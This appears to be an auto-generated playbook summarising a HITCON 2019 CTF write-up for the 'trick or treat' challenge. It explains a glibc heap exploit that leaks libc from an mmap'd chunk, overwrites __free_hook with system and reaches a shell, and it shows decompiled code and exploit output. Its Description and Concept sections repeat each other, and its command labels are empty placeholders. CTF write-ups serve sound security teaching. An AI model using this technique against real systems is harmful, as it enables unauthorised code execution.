# trick or treat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1FDED60B605596AB`
> Repository: pwning/public-writeup
> Original path: hitcon2019/trick_or_treat/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/trick_or_treat/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hitcon 2019
**Difficulty:** 

## Description

The binary is very simple. It can malloc arbitrary size of chunk and leak heap address. Besides, user can overwrite memory twice: Glibc may use mmap to allocate heap memory if the request chunk size is sufficient large enough. For example, if user request to allocate 16M heap memory, the proc map may look like this: Libc base address is leaked because heap memory is just below the libc base: libc_base = heap_addr + request_size + 0x1000 - 0x10. Also, scanf("%lx %lx") filters out non-hex character from input. After realizing none of one gadgets are useful for malloc_hook or free_hook, overwriting system to free_hook seems to be a promising idea as scanf only frees scratch buffer at the end. As a result, input 'c'*0x400 + ' ed' triggers system('ed') and lead to flag (thanks to b2xiao and jarsp):

## Concept

The binary is very simple. It can malloc arbitrary size of chunk and leak heap address. Besides, user can overwrite memory twice: Glibc may use mmap to allocate heap memory if the request chunk size is sufficient large enough. For example, if user request to allocate 16M heap memory, the proc map may look like this: Libc base address is leaked because heap memory is just below the libc base: libc_base = heap_addr + request_size + 0x1000 - 0x10. Also, scanf("%lx %lx") filters out non-hex character from input. After realizing none of one gadgets are useful for malloc_hook or free_hook, overwriting system to free_hook seems to be a promising idea as scanf only frees scratch buffer at the end. As a result, input 'c'*0x400 + ' ed' triggers system('ed') and lead to flag (thanks to b2xiao and jarsp):

## Objective

Reproduce the documented solution for trick or treat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

gdb

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
int main() {
    // ...
    __isoc99_scanf("%lu", &size);
    v7 = malloc(size);
    if ( v7 ) {
        printf("Magic:%p\n", v7);
        for ( i = 0; i <= 1; ++i ) {
            write(1, "Offset & Value:", 0x10uLL);
            __isoc99_scanf("%lx %lx", &v5, &v6);
            v7[v5] = v6; // QWORD!
        }
    }
    _exit(0);
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gdb-peda$ vmmap
Start              End                Perm      Name
0x0000558dc78ea000 0x0000558dc78ec000 r-xp      /ctf/asterisk_alloc
0x0000558dc7aeb000 0x0000558dc7aec000 r--p      /ctf/asterisk_alloc
0x0000558dc7aec000 0x0000558dc7aed000 rw-p      /ctf/asterisk_alloc
0x0000558dc8dbd000 0x0000558dc8dde000 rw-p      [heap]
0x00007f07f3621000 0x00007f07f3808000 r-xp      /lib/x86_64-linux-gnu/libc-2.27.so
0x00007f07f3808000 0x00007f07f3a08000 ---p      /lib/x86_64-linux-gnu/libc-2.27.so
0x00007f07f3a08000 0x00007f07f3a0c000 r--p      /lib/x86_64-linux-gnu/libc-2.27.so
0x00007f07f3a0c000 0x00007f07f3a0e000 rw-p      /lib/x86_64-linux-gnu/libc-2.27.so
...
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [+] Opening connection to {target_ip} on port 56746: Done
[*] heap_addr = 0x7fb3a11da010
[*] libc_addr = 0x7fb3a21db000
[*] free_hook = 0x7fb3a25c88e8
[*] Switching to interactive mode
$ !/bin/sh
$ whoami
trick_or_treat
$ cat /home/trick_or_treat/flag
<REDACTED_FLAG>
[*] Got EOF while reading in interactive

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2019/trick_or_treat/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/trick_or_treat/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
